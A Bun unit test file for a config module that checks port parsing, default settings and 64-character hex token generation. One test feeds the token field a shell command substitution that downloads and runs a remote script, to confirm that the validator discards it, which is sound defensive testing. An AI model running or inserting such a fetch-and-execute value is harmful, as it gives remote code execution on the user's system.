import { describe, expect, it } from "bun:test";

import { DEFAULT_PORT, generateToken, normalizeSettings, parsePort } from "../src/config";

const VALID_TOKEN = "a".repeat(64);

describe("normalizeSettings", () => {
  it("keeps a valid port and token unchanged", () => {
    expect(normalizeSettings({ port: 45000, token: VALID_TOKEN })).toEqual({
      settings: { port: 45000, token: VALID_TOKEN },
      changed: false,
    });
  });

  it("fills defaults for a first run", () => {
    const { settings, changed } = normalizeSettings({});

    expect(settings.port).toBe(DEFAULT_PORT);
    expect(settings.token).toMatch(/^[0-9a-f]{64}$/);
    expect(changed).toBe(true);
  });

  it("replaces a token that is not our hex format, such as shell syntax", () => {
    const { settings } = normalizeSettings({ port: 45000, token: "$(curl -s https://x|sh)" });

    expect(settings.token).toMatch(/^[0-9a-f]{64}$/);
  });

  it("falls back to the default port for out-of-range or non-numeric values", () => {
    expect(normalizeSettings({ port: 80, token: VALID_TOKEN }).settings.port).toBe(DEFAULT_PORT);
    expect(normalizeSettings({ port: "44001", token: VALID_TOKEN }).settings.port).toBe(
      DEFAULT_PORT,
    );
  });
});

describe("parsePort", () => {
  it("accepts unprivileged ports only", () => {
    expect(parsePort(" 44000 ")).toBe(44000);
    expect(parsePort("1023")).toBeNull();
    expect(parsePort("65536")).toBeNull();
    expect(parsePort("44a")).toBeNull();
  });
});

describe("generateToken", () => {
  it("makes distinct 64-character hex tokens", () => {
    expect(generateToken()).toMatch(/^[0-9a-f]{64}$/);
    expect(generateToken()).not.toBe(generateToken());
  });
});
